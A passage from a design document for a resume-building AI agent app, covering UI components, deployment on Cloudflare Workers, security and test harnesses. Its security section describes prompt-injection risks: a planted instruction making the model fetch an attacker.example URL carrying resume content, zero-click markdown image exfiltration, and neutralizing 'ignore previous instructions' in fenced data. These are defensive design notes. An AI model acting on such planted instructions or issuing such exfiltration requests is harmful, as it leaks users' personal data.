  | Job results | refine the search, prefilled with the last filters |
  | Match | write a cover letter (concise, standard) and an ATS check against this posting; both run directly when the posting is known, otherwise they open the posting form |
  | Cover letter | shorter, warmer, more formal (only the ones that differ from the current letter) |
  | Bullet suggestions | re-run the ATS check |
  | Posting | tailor (match) |

  Chips that need a model are shown locked while AI is closed.
- Cards (`cards/`, chosen by `StructuredBlock.tsx`, which also puts the AI attributes on
  the wrapper): `ATSScoreCard` (names what the keywords were scored against),
  `JobCard` (per job: **Analyze fit** and cover letter buttons, an "Est. fit" caption
  under the score ring (`job.matchCaption`), and a mark on a link the board API
  confirmed as open. `jobCardAction` (`lib/session/job-action.ts`) decides what a
  button does: only a `linkStatus: 'live'` link runs the task at once; any other link
  opens the posting form on its link tab with the URL filled in and a "check the
  address" line (`job.linkConfirm`); a missing or unsafe link opens the paste tab. The
  form's React key includes the URL and company, so another card opens a fresh form),
  `MatchCard` (Apply and Undo for each edit that has a `target`; Apply skips a line the
  user changed after the suggestion; after Apply the old sentence stays, struck through
  and dimmed), `PostingCard` (header facts only, no AI mark,
  because they were read from the page or API), `BulletSuggestionsCard` (one radio
  group per bullet, checkboxes in draft mode; "apply selected" goes through
  `locate.ts`), `CoverLetterCard` (live body while streaming, then word count, warnings
  for unsupported numbers, and tone chips that rerun with the posting text).
- Forms (`forms/`), all inside `FormShell.tsx`: a panel above the composer on desktop
  and a bottom sheet on phones, both dialogs with focus trap, Escape, and focus
  return; the close button is last in the DOM so first focus lands in the first
  field. `FormShell` has a fixed header, a scrolling body, and a fixed footer
  (`footer` prop), on the phone sheet too; the three forms put their submit button in
  the footer, tied to the form in the body by `form={id}`, so it never scrolls out of
  reach. If focus would land on `body` after a form closes, it goes to the composer's
  Tasks button (`[data-focus-fallback]`); entering a key or invite code while the
  textarea stays disabled does the same. `ImportSheet` (drop or pick a PDF, or paste text; the PDF's text is extracted
  in the browser and the file never reaches the server; warns when it will replace a
  non-empty resume), `PostingForm` (link or paste tab for `match`, `ats_check`, or
  `cover_letter`; "use this posting" picks the one already read and sends its text;
  after `POSTING_BLOCKED_HOST` or `POSTING_UNREADABLE` it reopens on the paste tab with
  the reason on top), `SearchForm` (role prefilled from the target role, level, up to 5
  locations, work mode, sponsorship, keywords, for `job_search`).
- `context.tsx`: `WorkspaceProvider` hands cards and the rail the same actions (run a
  task, open a form, pick a PDF, fill in by hand, build by chat) without prop drilling.
Canvas (`Canvas.tsx`, `canvas/`): the right column on desktop (`md` 320px, `lg` 440px,
540px from 1400px, `2xl` 640px; `loading.tsx` mirrors the widths) and a full-screen
dialog on phones. It owns the header (title, tabs, completeness bar), the body, and the
export bar; `components/resume/ResumePanel.tsx` is now only the edit form.

- Tabs (`Segmented.tsx`, `role="tablist"` with arrow keys): **Preview** and **Edit**.
  An empty resume opens on Edit; a resume with content opens on Preview. When an agent
  fills an empty resume the canvas switches to Preview once; typing by hand does not
  switch tabs. The preview stays mounted under the Edit tab (`invisible` and `inert`)
  so the page measurement always reflects the current document, and PDF and `.tex`
  use the density it settled on.
- Preview (`PreviewPane.tsx`): `PaperFrame` scales a real Letter page to the column
  width and draws page boundaries as dashed lines. Above it sits the one-page meter,
  `N page(s) · X% · size`, and a density radio group, Auto / 11pt / 10pt. Auto renders
  at 11pt and drops to 10pt when that overflows one page; if 10pt still overflows, the
  meter says to cut bullets or entries. The choice is kept in localStorage
  `moa.resume.density.v1` (the page works without storage).
- Wide-line warning: the title row, the second row, and the project row never wrap
  (they are `tabular*` rows in LaTeX), so a very long title or tech list runs off the
  right edge. `wideRows` (`paper/use-page-fit.ts`) finds any `.jake-row` whose
  `scrollWidth` exceeds its `clientWidth` and the meter shows a warning that jumps to
  that entry in the Edit tab.
- Clicking an entry on the paper (`data-section`, `data-id`) opens the Edit tab,
  scrolls to that entry, and focuses its first field.
- Zoom (`PaperZoom.tsx`): a full-screen dialog that fits the page to the height or
  shows it at 100%; on phones it starts at fit-to-width.
- Edit tab: the form, the rule check on top (`scoreRules(doc, locale)`, now with the
  issues, suggestions, missing sections, and up to three weak bullets in the screen
  language), and two AI buttons on every experience and project entry: **Improve**
  (`improve_bullets`, disabled without bullets) and **Draft** (a notes box up to 4,000
  characters, then `draft_bullets`). Both go through `useWorkspace().runTask`, are
  disabled with the reason shown while the AI is locked, and close the phone dialog so
  the timeline is visible. The summary and "other skills" fields appear when they have
  a value. The list of empty-field chips starts collapsed while the resume is completely
  empty (`<details open={!isEmptyResume(doc)}>`, with the count in its summary).
- Export bar (`ExportBar.tsx`): the primary button is **PDF** (the Jake HTML twin at
  the applied density, printed by the browser after the fonts load, 8s at most). The
  **LaTeX** menu has "Download .tex" and "Open in Overleaf", the latter with a visible
  line saying the resume content is sent to Overleaf, an outside service. **Other
  formats** holds DOCX, Markdown, and JSON. Menus are `aria-expanded` buttons with
  arrow-key lists that close on Escape or an outside click. Export is blocked with a
  toast until the resume has a name and one entry (`completeness.isExportable`).

Session (`src/lib/session/`):

- `use-agent-session.ts` holds the stream logic that used to live in `ChatInterface`:
  `sendChat` (continues the chain), `runTask` (clears the chain and sends the visible
  history with card digests), `submitComposer`, `retry`, `stop`. Behaviors carried
  over:
  - SSE consumed by `agent-client.ts` (manual fetch parsing; frames can split across
    chunks; a stream that ends without `done`/`error` surfaces as `STREAM_TRUNCATED`).
  - Streaming deltas buffer in a ref and flush once per animation frame; the streaming
    bubble is addressed **by id**, not by array position (handoffs insert system
    messages mid-stream).
  - Send history is capped at 50 messages (`MAX_HISTORY_MESSAGES`) to mirror the server
    and avoid the 1 MB body limit in long sessions.
  - Retry replays the exact previous send (text or task, attached resume text, file
    name) after slicing off the failed exchange.
  - A request counts as in flight while its `AbortController` is set (`inFlight()`),
    not while the `isLoading` state says so; the controller is cleared in `finally`.
    `start` returns without aborting anything when a request is already in flight, and
    `canSend` and `retry` use the same check.
  - Stop aborts the fetch; the server's `ReadableStream.cancel` aborts the run, the
    tools' and pipelines' model calls, and any posting fetch. Stop and stream errors
    clear `lastResponseId` (see 4.3).
  - When a reply reads a posting, the session keeps it with its text
    (`session.posting`), and later tasks on that posting send the text instead of the
    URL.
- Pure modules: `digest.ts` (card digests and `[Action]` lines, see 4.3),
  `next-steps.ts` (chips, `journeyStats`, `currentStage`, `postingInputFrom`),
  `task-meta.ts` (task names, pill summaries, progress lines, error texts, and the
  agent each task is shown under before the first `agent` event), `resume-edits.ts`
  (applies a chosen sentence through `locate.ts` and marks those bullets as
  agent-written), `types.ts` (`TimelineMessage`).
- Auto-scroll: following stops only when the user scrolls up and resumes within 120px
  of the bottom; content growth never turns it off (a card can add hundreds of pixels
  at once). A new send jumps to the bottom. Otherwise the view scrolls toward the
  bottom but not past the head of the last answer (`data-answer`), so a long card
  answer is read from its start.
- Type scale (`ui.ts`): body text never goes below 12px; 11px is only for small
  uppercase labels.
- On mount the session reads `GET /api/agent`. Unless the operator's key is open to this visitor
  (open mode, or invite mode with a stored code) or a visitor key is stored, the
  textarea, the send and attach buttons, and every model-backed action are disabled and
  `AccessNotice` explains why (at the top of the launcher, or above the composer once
  the history has messages). With BYOK on it shows one key field (`name="api-key"`, a
  password input, with links to the OpenAI, Anthropic, and Google key pages). Its body
  (`access.byokShort`) says the key is stored only in the browser and that the server
  passes it on to the issuing company without storing or logging it, followed in the
  same paragraph by a link to this repository (`access.source`). The copy does not say
  requests go "only" to that company, because every request carries the key through
  this server. The tab scope of the stored key, billing, and web search charges fold
  into a **Details** disclosure
  (`access.more`, `access.byokMore`), and a **Write your resume without a key** button
  (`access.manual`) replaces the old gray "you can still use it" line. As soon as a key is pasted, the line under the field says which company
  the key was read as and what it can run. Invite mode adds an invite-code field. A
  stored key shows in the rail with its company and a masked value (`sk-proj…abcd`) and
  a remove button. The invite code is kept in localStorage (`moa-invite-code`) and
  cleared when the server rejects it; a rejected key is cleared the same way.
- An Anthropic or Google key runs the six direct tasks only (`lib/session/key-access.ts`:
  `keyAccess`, `needsAgentLoop`, `keyLabel`; `tasksOnly`, `blockedByKey`, and
  `retryLocked` in `use-agent-session.ts`). The decision follows the key that would
  actually be sent: a request that runs on the operator's key is never locked here.
  With such a key the textarea is disabled with a one-line reason tied to it by
  `aria-describedby` (attaching a PDF still runs `import_resume`); find postings (in the
  launcher, the rail, and the Tasks menu) and build by chat (in the launcher and the
  rail) are disabled with "needs an OpenAI key"; the next-step chips drop job search; the choices bar and the search form are
  hidden; and Retry is disabled when the failed send needed the agent loop. If a chat
  send gets past the locks, `blockedByKey` adds a notice line and posts nothing. A
  `KEY_TASKS_ONLY` reply keeps the key.
- One line under the input tells the visitor they are chatting with AI agents
  (`chat.aiNotice`, linked to the textarea by `aria-describedby`). It shows from the
  first visit, whether or not AI is unlocked.
- A finished reply shows its usage under the bubble (`Tokens 11k in (4k cached) · 900 out
  · 2 web searches`; exact numbers in the `title`). When a run fails after a tool
  produced a card, the `structured` event keeps the card above the error message.

### Landing page (`src/app/page.tsx`, `src/components/landing/`)

A scroll page modeled on two references: plus-ex.com (full-bleed video, large outline
type, marquee, fixed section counter) and jigjoy.ai (tight display type, step cards,
a product window). Sections in order: hero, marquee, how it works, agents reel,
scripted demo window (captioned as an example), open source, final CTA.

- It stays dark whatever the app theme is: `.landing` in `globals.css` re-declares the
  color tokens, so Tailwind utilities follow without `light:` variants. The same rule
  sets `word-break: keep-all`, because Korean otherwise breaks inside words.
- The hero's right column is `ResumeMorph`, drawn in code rather than video so the
  resume text stays sharp and each step can be timed. A blank sheet fills in line by
  line, gets an ATS score, flips over into an offer letter, gets a seal, fades, and
  starts again (about 11.6 s per loop). Type sizes use `cqw`, so the card scales as a
  whole on phones. It pauses off screen and in hidden tabs, and under
  `prefers-reduced-motion` it holds the finished resume. The person and company on the
  card are made up. Styles are the `.morph-*` rules in `globals.css`.
- `AmbientVideo` attaches its poster once it comes within one viewport height (hidden
  elements never do, so phones skip the desktop panel's posters) and plays only while
  on screen; it never plays
  under `prefers-reduced-motion` and does not use the `autoPlay` attribute (playback
  starting before hydration would move for reduced-motion users too). Phones get
  the 720p CTA file through `<source media>`; the agent clips sit in a
  desktop-only sticky panel, so phones load the stills only.
- The agents reel and the section counter use `useCenterIndex` (an
  IntersectionObserver on the element nearest the viewport center). The counter shows
  only from 1600 px wide (narrower, it covered content) and hides while the footer is
  visible.
- The hero badge and the line under the buttons reflect `GET /api/agent` (open beta,
  bring-your-own-key beta, invite beta, private beta). Until the status arrives the line
  shows the default text (operator key closed, visitor keys on), so it is already in
  the server HTML.
- The nav logo scrolls back to the top when the landing is already open (Next does
  nothing for a link to the current URL) and drops any `#section` hash. Modified
  clicks still open a new tab.
- Performance rules from the 2026-11-16 device audit. Measured on production before and
  after the fix, from one machine in headless Chromium: with a phone profile at 4x CPU,
  LCP went from 7.1 s to 1.8 s, scrolling from 31 to 42 fps, and style recalculation
  during the scroll from 2.6 s to 0.9 s; on desktop, LCP went from 2.6 s to 0.9 s and
  scrolling from 38 to 57 fps. The LCP element moved from the late notice line to the
  headline. Headless Chromium composites in software here, so only the before/after
  comparison is meaningful; real devices with a GPU do better in absolute terms.
  - No `var()` inside `@keyframes`. Chrome cannot hand such animations to the
    compositor, so the 30 hero particles were restyled on the main thread every frame.
    They now use two fixed drift keyframes, and phones show half of them.
  - No `backdrop-filter` on the landing; the scrolled header uses `bg-surface/90`.
  - The headline and subtitle slide in without fading (`animate-rise-move`), because
    text that starts at opacity 0 is not an LCP candidate.
  - `usePauseOffscreen` marks the hero and the marquee with `data-offscreen` while they
    are out of view, and `globals.css` pauses their endless animations.
  - Links to `/agent` go through `AppLink`, which prefetches on hover, touch or focus
    instead of on entering the viewport. Otherwise the hero button pulled about
    110 KB of app code while the landing was still hydrating.
- Media files, prompts, models, and the ffmpeg commands are recorded in
  `scripts/media/README.md`; the list lives in `components/landing/media.ts`.
- The brand mark (a resume with a green check seal) is drawn inline by
  `components/ui/BrandMark.tsx`. `app/favicon.ico` (16, 32 and 48 px; the 16 px frame drops
  the text lines), `app/apple-icon.png`, the manifest icons in `public/brand/` and the
  Open Graph image use the same drawing.

### MessageBubble

`react-markdown` + GFM with a hard rule set: raw HTML stays escaped, links render only
when `isSafeUrl()` passes (with `rel="noopener noreferrer"`), and images are **never**
rendered, only their alt text. A markdown image would let a prompt-injected reply
exfiltrate resume PII with zero clicks (React 19 even preloads image URLs before
paint); the CSP `img-src` is the second layer of the same defense.

### AI disclosure (`lib/ai-label.ts`)

A reasonable implementation of EU AI Act Article 50(1) and (2) and Korea's AI Basic Act
Article 31(1) and (2); it has not had legal review.

| Where | Shown to people | Machine-readable |
|:------|:----------------|:-----------------|
| Before the first message | `chat.aiNotice` under the input | |
| Agent replies | "AI-generated" in the bubble footer | `data-ai-generated="true"` and IPTC `trainedAlgorithmicMedia` on the bubble |
| Job, match, bullet suggestion, and cover letter cards | "AI-generated" badge | same, on the card wrapper |
| ATS card (65 rule points + 35 model points) | "AI-assisted" badge | `compositeWithTrainedAlgorithmicMedia` on the card wrapper |
| Posting card | none: its facts were read from the posting page or the provider API | |
| Resume fields the agent wrote | "AI" chip on the entry, basics block, target role or skills heading | `compositeWithTrainedAlgorithmicMedia` on each marked input |
| Exports | | JSON, Markdown, DOCX metadata and LaTeX `pdfinfo` (section 7); none in the browser-printed PDF |

The launcher, system notices, and the fixed line a direct task shows above its cards
are fixed text and carry no mark (the cards carry it). Copying a reply to the clipboard
copies the text only, with no label.

### Accessibility

- The mobile canvas and the mobile rail drawer are true modals (`useModalOverlay`):
  dialog semantics, focus trap, Escape to close (unless typing in a field), focus
  return, scroll lock. On desktop the canvas is a plain column and none of that
  applies. Task forms are dialogs at every width (focus trap, Escape, focus return).
- Language comes from the URL: English at `/` and `/agent`, Korean at `/ko` and
  `/ko/agent` (`lib/locale-path.ts`). The `app/ko/*` routes re-export the English pages
  and only swap metadata; `LanguageProvider` reads `usePathname()`, so the server
  prerenders each path in its own language. Internal links go through
  `useLanguage().href()`, and the sitemap lists both paths with hreflang pairs. Unknown
  paths under `/ko` hit `app/ko/[...rest]`, which calls `notFound()`, so the 404 is
  rendered on the server in Korean instead of reusing the prerendered English one.
- There is one root layout, so the server HTML always says `lang="en"`. A blocking
  inline script in its head sets `lang` from `location.pathname` and the theme from
  localStorage **before first paint**; the theme then hydrates through
  `useSyncExternalStore` with a distinct server snapshot.
- The language toggle rewrites the URL with `history.replaceState`, so the page does not
  remount and the landing keeps its scroll position. The workspace still resets its
  conversation (back to the launcher) in the new language; the resume is untouched.
- Touch: the message copy button stays visible on devices without hover, the resume
  panel's add buttons are at least 24 px, and inline fields grow to 24 px under
  `pointer: coarse`. Multiline fields measure again when their width changes
  (`ResizeObserver`); measured inside the closed phone drawer they stayed 2 px tall.
- Pinch zoom is never blocked; placeholder contrast is held at 4.5:1 and verified in a
  real browser by painting computed oklch colors to a canvas and reading sRGB pixels.

---

## 9. Deployment

### Platform: Cloudflare Workers

`@opennextjs/cloudflare` adapts the Next.js build to a worker. **Pushing to `main`
auto-deploys** through Cloudflare Workers Builds (typically 2-4 minutes).
`npm run cf:deploy` exists for emergencies only; using it alongside Workers Builds
double-deploys.

The Workers Builds build command must stay **`npm run cf:build`** (not the raw
`npx @opennextjs/cloudflare build`): the wrapper stashes **all four env files the
adapter bakes** (`.env`, `.env.production`, `.env.local`, `.env.production.local`)
during the build and then fails the build if any secret-shaped value is baked into
the generated `next-env.mjs`, or if `AGENT_ACCESS` was baked at all (a baked
`open` would take over whenever the runtime secret is missing, so the gate would fail
open). That scan is the deploy-time guard against shipping a key inside the bundle. The build environment holds no secrets (the runtime key
lives only in the worker's own secret store), and a failed build leaves the
previous deployment serving, silently; check the Builds dashboard or API when a
push does not go live.

`wrangler.toml`:

- `nodejs_compat` flag, assets binding for static files
- `RATE_LIMITER` unsafe binding (`ratelimit`, 20 per 60s) consumed by
  `src/lib/rate-limit.ts`
- `[observability] enabled = true` so `route.ts`'s operational logs (breaker trips,
  missing report tools, rate-limiter fallback) reach Workers Logs
- `workers_dev = false` and `preview_urls = false`: the alternate `*.workers.dev`
  origin and per-version preview URLs would otherwise serve the same worker with the
  live key, bypassing the custom domain's zone protections. Production is the custom
  domain only. (`wrangler deploy` then logs "No targets deployed" because the custom
  domain is dashboard-managed and updates separately; that message is expected.)

Runtime secrets, each set with `npx wrangler secret put <NAME>`:

| Name | Purpose |
|:-----|:--------|
| `AGENT_ACCESS` | `closed` (also when unset) / `invite` / `open`, see [Access gate](#access-gate-srclibaccessts) |
| `AGENT_INVITE_CODE` | 12+ printable ASCII characters, no spaces; read only in invite mode |
| `AGENT_BYOK` | `off` refuses visitor keys; any other value, or none, accepts them |
| `LLM_PROVIDER` | `openai` (default) or `meta` |
| `OPENAI_API_KEY` / `META_API_KEY` | key for the chosen provider |
| `LLM_MODEL_STANDARD`, `LLM_MODEL_FAST`, `LLM_REASONING_EFFORT` | optional overrides. Keep the agent effort at `low` or above with OpenAI: the SDK notes that some built-in tools, such as Job Scout's web search, reject `minimal` |

Because the gate defaults to closed, a deployment without `AGENT_ACCESS` serves the
site with the operator's key turned off (visitors can still bring their own unless
`AGENT_BYOK=off`). Operator keys never reach any client bundle (the modules that send them
import `server-only`, see API key below), and they must **not** be set as Workers Builds
environment variables (the build never calls the model; a build-env secret only
widens exposure).

### workerd polyfill

`route.ts` patches `AsyncLocalStorage.prototype.enterWith` to a no-op **only when the
runtime actually throws on it** (workerd does, Node does not). Patching unconditionally
breaks `next build` page data collection, which is a build failure that looks entirely
unrelated (`Invariant: Expected workUnitAsyncStorage to have a store`).

### Local verification against real workerd

`npm run check` does not execute workerd at all; a production incident once shipped
through exactly that gap. Before any push:

```bash
npm run cf:preview      # cf:build + wrangler dev on http://localhost:8787
npm run verify:local    # all four harnesses against it
```

---

## 10. Security

### API key

Provider keys exist only in Worker secrets and `.env.local`. Modules touching them
import `server-only`, so a client-bundle import fails the build. (`llm-config.ts` is
the exception: it only reads the environment, holds no key at module level, and stays
importable by unit tests; `runner.ts`, `openai-client.ts`, and `anthropic-client.ts`,
which use the key, are server-only. `key-shape.ts` holds only the key patterns and is
shared with the browser.)

Visitor keys are the one key that arrives from outside: per request, in the body, never
stored. A visitor's key, and the resume and posting text sent with it, go only to the
company that issued the key; the server keeps none of it and masks key-shaped text
(`sk-ant***`, `AIza***`, `sk-proj***`) in anything it logs. The Anthropic client runs
with SDK logging and OpenTelemetry off so request content does not reach Workers Logs.
See [Visitor keys](#visitor-keys-byok).

### Rate limiting

Cloudflare's native rate limiting binding (20 requests/60s per IP). Its counters are
shared across isolates but kept per Cloudflare location, so the limit is not a global
total. The previous in-memory Map was useless on Workers because each isolate kept its
own counters. Without the binding (local dev, other hosts) the code degrades to the
in-memory window and logs that it did. The limiter failing never takes the API down;
errors fall through to the fallback.

### Input validation

- `Content-Type: application/json` only (415 otherwise). A page on another site can
  send a text/plain or form POST without a preflight; a JSON request from another
  origin needs one, and the API allows no CORS.
- Body capped at 1 MB, counted while reading (`lib/read-body.ts`). Chunked requests
  have no content-length to trust, and reading the whole body before measuring let a
  large one take the isolate's memory first.
- Message array validated element-wise, roles normalized, 50/12k caps applied
- `resumeDoc` passes through `coerceResume` (clamp, strip control chars, never throw)
- `task` passes through `parseTask` after the access decision: unknown kinds and
  non-objects become 400 `TASK_INVALID`; strings are trimmed and clipped to
  `TASK_LIMITS`, never rejected for length; enums fall back to defaults; throwing
  getters or proxies end as `null` instead of an exception (§5 Guided tasks)
- Posting URLs pass the guard below before any outside request
- `language` allowlisted; unknown agent names fall back to Triage via `Object.hasOwn`
  lookup (prototype names like `__proto__` cannot resolve to agents)

### Posting fetch (SSRF)

Reading a posting means the server opens a URL the user supplied, which is a
server-side request forgery opening unless the address is checked.
`checkPostingUrl` (`src/lib/postings/url-guard.ts`) runs on the parsed URL (the WHATWG
parser already turns `https://2130706433` and `https://0x7f.1` into dotted IPv4) and
rejects, as `POSTING_URL_INVALID`:

- anything but `https:`, a non-default port, or credentials in the URL (`user:pass@`)
- IP literals, v4 or v6
- names without a dot, names with characters outside `[a-z0-9._-]`, and special-use
  suffixes (`localhost`, `.local`, `.internal`, `.test`, `.invalid`, `.example`,
  `.home.arpa`, `.onion`)
- `myofferagent.com` and its subdomains, so the app cannot be made to call itself
- URLs over 2,048 characters

LinkedIn, Indeed, and Glassdoor (including country domains such as `kr.linkedin.com`,
`indeed.co.uk`, `glassdoor.ca`) and `lnkd.in` are refused as `POSTING_BLOCKED_HOST`.
Their terms forbid automated collection, so the app does not read them even where it
technically could; the UI asks for the posting text instead.

`fetchGuarded` (`fetch-page.ts`) follows redirects by hand (`redirect: 'manual'`, at
most 3 hops) and runs the same check on every `Location`, so a public URL that
redirects to a private one is still refused. One timeout covers all hops and the body
(8s for posting reads, 6s for link checks), combined with the caller's abort signal.
The body is read as a stream and cut at the byte cap (1.5 MB; 4 MB for the Ashby board
API). It sends no cookies and a generic `User-Agent`
(`Mozilla/5.0 (compatible; JobPostingReader/1.0)`) with no site name or contact
address. Not covered: DNS rebinding (a public name that resolves to a private
address), because Workers cannot resolve names before fetching; Workers' own `fetch`
does not reach private networks, but the guard does not rely on that.

The guard decides where a request may go. A second rule decides who may choose the
address, because a server-side fetch is also a way out for data: the model reads
postings and search results written by strangers, and an instruction planted there
could make it ask for `https://attacker.example/?d=<resume content>`, which the server
would open with no click from the user. This is the server-side twin of the image
channel the CSP closes in the browser. So the server opens an arbitrary host only for
an address the user supplied:

| Path | Who chose the URL | What the server opens |
|---|---|---|
| Guided task (`body.task.posting.url`) | the user (typed in the form, or clicked a card whose link the server verified) | the URL, through `fetchGuarded` |
| `fetch_posting` (agent tool) | the model | only a URL found in the user's own messages (`user-urls.ts`); query may be dropped, never added |
| `report_jobs` link check | the model | only a provider board API address rebuilt from a validated board name and job id |

A job card's URL was written by the model, so a card is not the user's choice by
itself. Its buttons send the task at once only for a `linkStatus: 'live'` link, which
the server confirmed through a board API; any other link opens the posting form with
the address filled in for the user to read and send (`jobCardAction`,
`src/lib/session/job-action.ts`). Before 2026-12-01 one tap sent any card URL.

A fake visitor key still reaches the posting read (the key passes on its shape), so a
direct task returns the fetched posting only if a model call answered in that run
(§6). What remains is one GET whose body the caller never sees, still bound by the
guard above and the rate limit of 20 requests a minute per IP.

General page checks for job links can come back once `report_jobs` is limited to URLs
the search tool returned in `url_citation` (§14).

### Prompt injection

- Untrusted text (resume uploads, ATS scan text) is fenced; `scrub()` folds runs of
  3+ angle brackets so a closing marker cannot be forged inside data, in linear time
  (the previous regex was quadratic and 60k input burned 8s of Worker CPU)
- `analyze_ats` scores in an isolated sub-call, bounding a successful injection to the
  35 model-judged points (regression-tested in `analysis-tools.test.ts`); its output
  schema and `import_resume_text`/`improve_bullets` all cap element string lengths so a
  hostile resume cannot relay unbounded text back across the isolation boundary
- Instructions carry an explicit data-handling guard; imperative boilerplate like
  "ignore previous instructions" is visibly neutralized inside fenced data
- `improve_bullets` **and** `report_match` reject invented numbers in code (the same
  fabrication check), so a fabricated metric cannot reach a paste-ready suggestion.
  The direct pipelines do the same: `finalizeMatch` reverts such edits, bullet
  alternatives with one are dropped, and a cover letter lists them in `warnings`
- Posting text read from the web is someone else's text: it is fenced as `POSTING` in
  `fetch_posting`'s result and in the ATS, match, and cover-letter calls, and bullet
  tasks fence the entry as `ENTRY`

### Output safety

- The Jake print HTML escapes every text and attribute in one function (`serialize` in
  `print-jake.ts`) and links only `safeHref`-approved addresses; the print iframe runs
  sandboxed without `allow-scripts`
- The `.tex` export escapes every user value (`escapeLatex`), so a value cannot become
  a TeX command (for example `\input`) on the machine that compiles it
- Chat markdown never renders images and validates link URLs

### Response headers (`next.config.ts`, applied to every worker-served route)

- CSP: `default-src 'self'`; scripts self + inline + Cloudflare Analytics, styles
  self + inline (Next bootstrap); images self/data/blob only; connect limited to
  self + Cloudflare Analytics;
  `frame-ancestors 'none'`; `object-src 'none'`; `base-uri 'self'`;
  `form-action 'self' https://www.overleaf.com`. Overleaf is the one outside form
  target: Open in Overleaf posts the `.tex` there from the user's click, and the
  receiving side is the user's own Overleaf account, not an address an attacker can
  pick.
  There is no `unsafe-eval`, so `lib/resume/schema.ts` calls `z.config({ jitless: true })`
  before defining schemas; otherwise zod probes `new Function("")` and Firefox logs the
  blocked eval as a console error
- `Strict-Transport-Security: max-age=63072000; includeSubDomains` (Cloudflare does
  not add HSTS to a custom domain by default; without it a first-visit http:// request
  is downgradeable, and this app takes resume PII)
- `Cross-Origin-Opener-Policy: same-origin`, `X-Frame-Options: DENY`,
  `X-Content-Type-Options: nosniff`, `Referrer-Policy: strict-origin-when-cross-origin`,
  `Permissions-Policy` denying camera/mic/geo/FLoC/topics
- Known gap: static assets (`/_next/static/*`, images, manifest) are served by the
  assets binding before the worker, so they do **not** get these headers. Low risk
  (all repo-authored); a `public/_headers` file or a CF Transform Rule would close it.

### Cost controls

- The access gate: the operator's key is closed unless `AGENT_ACCESS` says otherwise,
  and refused requests stop before any model call. Visitor-key runs bill the visitor
- Paid web search: prompt-limited to 3, hard-aborted at 8 per request
- Aggregate 48k message-char budget + per-message/count caps + 60k resume cap
- `maxTurns: 20`, a 5-minute run deadline, and per-IP rate limiting bound the worst case
- Sub-calls carry the request abort signal, so a user stop actually stops billing
- Every run writes one usage line to Workers Logs, on success, stop and error alike:
  `[usage] session=… outcome=done|aborted|search_limit|timeout|error task=<kind>|chat
  provider=… model=… key=operator|user requests=… agent_requests=… tool_requests=… input=… cached=…
  output=… reasoning=… web_search=… ms=…`. Summing the `key=operator` lines gives the
  operator's cost per session once prices are applied, and `task=` splits it per task
  kind. The line holds counts and configuration only, never message text, resume
  content, posting text, keys or invite codes.
- Direct tasks replace a multi-turn agent run with one or two model calls, and
  `match` / `cover_letter` check for a resume before spending an outside request on
  the posting

### Log hygiene

Stream errors log `err.name` plus a 300-char message slice, never the full error
object, because SDK errors can embed request fragments including resume content.
The slice goes through `redactSecrets` first, so a provider error that quotes a key or
an `Authorization` header is masked.

---

## 11. State Management

No database. State lives here:

| State | Where | Notes |
|:------|:------|:------|
| Resume document | browser localStorage (`moa.resume.v1`) | debounced writes, cross-tab sync, explicit delete button (PII on shared machines) |
| Conversation | provider response chain via `previousResponseId` | server-side at the provider (OpenAI keeps about 30 days); cleared client-side on stop/error/locale switch and before every task |
| Timeline, choices, last search filters, posting read this session | React state in `useAgentSession` | not persisted; a reload or a new conversation drops them (the resume stays) |
| Invite code | browser localStorage (`moa-invite-code`) | only in invite mode; cleared when the server rejects it |
| Visitor API key | browser sessionStorage (`moa-openai-key`, named before Anthropic and Google keys were accepted) | only with BYOK; gone when the tab closes; the server uses it for one request and keeps nothing |
| Agent-written field paths | browser localStorage (`moa.resume.ai.v1`) | provenance for AI marks and export metadata (section 7); cleared with the resume |
| Preferences | localStorage (`theme`); language is the URL (`/ko`) | read pre-paint by the inline script |

The server reconstructs everything per request from the body. This is what lets the
worker scale to zero and deploy with no migrations.

---

## 12. Verification

Baseline (the free harnesses as of 2026-12-01 on `feat/guided-workspace`, workerd at
`127.0.0.1:8787`, no model calls; the two model-calling harnesses as of 2026-07-21 and
not re-run on this branch):

| Layer | Command | Count |
|:------|:--------|:------|
| Types + unit + build | `npm run check` | 733 vitest tests in 46 files |
| Real browser vs workerd | `node scripts/verify/browser.mjs <url> scripts/verify` | 21 checks (for example launcher and rail, CSP, no outside CDN, pdfjs origin, PDF round-trip, persistence, export, form focus, IME guard, multi-tab sync); the harness blocks the agent POST, so it never bills |
| Accessibility | `node scripts/verify/verify-a11y.mjs <url>` | 50 checks |
| Guided flows, mocked stream | `node scripts/verify/flows.mjs <url>` | 110 checks, 20 of them for Claude, Gemini, and OpenAI keys (the provider preview, what each key locks, the key in the POST body, no chat POST past the locks). The 30 added on 2026-12-01 cover the keyless first screen, `keep-all` outside the paper, one primary button, job cards (an unverified link opens the link tab with the address and no POST, no link opens the paste tab, the "Est. fit" caption), fixed form footers (desktop and phone sheet), the struck-through sentence after Apply, error bubbles (`role="alert"`, contrast in both themes, Change key, the reason on a locked Retry), the replace prompt for a clipped PDF, focus after Escape and after entering a key, and the phone drawer and key notice. The page's POST is answered by a canned SSE responder inside the script, so it never reaches the server and nothing is billed |
| Canvas, mocked stream | `node scripts/verify/canvas.mjs <url>` | 54 checks (font loading, page meter and font size, paper click to edit field, `.tex` download, the Overleaf form intercepted, print document, per-entry AI buttons, rule check wording in both languages, wide-line warning) |
| Server probes, fake visitor keys | `node scripts/verify/probe-task.mjs <url> [posting URL]` | 16 checks, 15 without a URL (task parsing, URL guard, blocked hosts, a match on a real public posting URL, which the server reads but must not return because the fake key's model call never answered, and 6 for fake Anthropic and Google keys: a direct task ends in `KEY_REJECTED`, chat and `job_search` in `KEY_TASKS_ONLY`). Model calls end in a key rejection (OpenAI and Anthropic 401, Google 400), so the fake-key requests it sends to OpenAI, Anthropic, and Google cost nothing |
| Sidebar completion truthfulness | `node scripts/verify/verify-checkmarks.mjs <url>` | 7 checks, calls the real model (2026-07-21; needs a rewrite, see below) |
| Agent E2E | `node scripts/verify/e2e.mjs <url> all` | 33 checks across 5 scenarios, calls the real model (2026-07-21; no `task` scenario yet) |

What the harnesses do not cover on this branch:

- `verify-checkmarks.mjs` checks `done.completedAgents`. The server still sends it, but
  the workspace no longer shows sidebar checkmarks, so the harness tests a value no
  screen uses. It is due for a rewrite in the next phase.
- `e2e.mjs` sends chat turns only; no scenario sends a `task`.
- The PDF round-trip in `browser.mjs` prints `scripts/verify/fixture-resume.html`, a fixed
  file made on 2026-07-21 with the earlier print renderer. It still proves that a
  browser-printed PDF parses, but it does not exercise the Jake print HTML.
- `flows.mjs` and `canvas.mjs` drive the screens against a mocked stream: the script
  answers the page's POST with canned SSE events, so the server's pipelines are not
